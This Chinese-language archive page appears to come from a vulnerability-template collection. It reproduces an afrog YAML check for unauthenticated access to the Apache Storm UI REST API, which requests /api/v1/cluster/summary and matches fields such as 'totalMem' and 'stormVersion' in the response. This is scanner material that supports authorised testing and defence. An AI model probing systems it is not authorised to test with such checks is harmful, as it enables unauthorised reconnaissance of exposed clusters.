---
title: 'storm-unauthorized-access: Apache Storm Unauthorized Access'
cve: ''
severity: 中危
type: ''
vendor: apache
product: Apache Storm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/storm-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/MsdENTFyuZZTTkychwEWxWAoUbTHzVw0pi-s_mJjwdruhqf70d-Zf3vLKgkzRUdkUAkaKjnIjugoMV747YLcSKqJ1MqO
references:
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+34
- https://developer.volcengine.com/articles/7381546902229090314
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
- https://mygit.osfipin.com/release/58275738
- https://storm.apache.org/security-model.html
- https://security.snyk.io/vuln/SNYK-JAVA-ORGAPACHESTORM-16322970
- https://www.sentinelone.com/vulnerability-database/cve-2026-41081/
---

# storm-unauthorized-access: Apache Storm Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MsdENTFyuZZTTkychwEWxWAoUbTHzVw0pi-s_mJjwdruhqf70d-Zf3vLKgkzRUdkUAkaKjnIjugoMV747YLcSKqJ1MqO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Apache Storm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Storm Unauthorized Access

## PoC

```yaml
id: storm-unauthorized-access

info:
  name: Apache Storm Unauthorized Access
  author: pikpikcu
  severity: medium
  verified: false
  reference:
    - https://storm.apache.org/releases/current/STORM-UI-REST-API.html
  description: |-
    Apache Storm Unauthorized Access
  tags: storm,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /api/v1/cluster/summary
    expression: response.status == 200 && response.body.bcontains(b"{\"totalMem\":") && response.body.bcontains(b"\"stormVersion\":")
expression: r0()
```

独立文件：[`pocs/2025/2025_storm-unauthorized-access-apache-storm-unauthorized-access.yaml`](../../pocs/2025/2025_storm-unauthorized-access-apache-storm-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/storm-unauthorized-access.yaml
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+34
- https://developer.volcengine.com/articles/7381546902229090314
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
- https://mygit.osfipin.com/release/58275738
- https://storm.apache.org/security-model.html
- https://security.snyk.io/vuln/SNYK-JAVA-ORGAPACHESTORM-16322970
- https://www.sentinelone.com/vulnerability-database/cve-2026-41081/
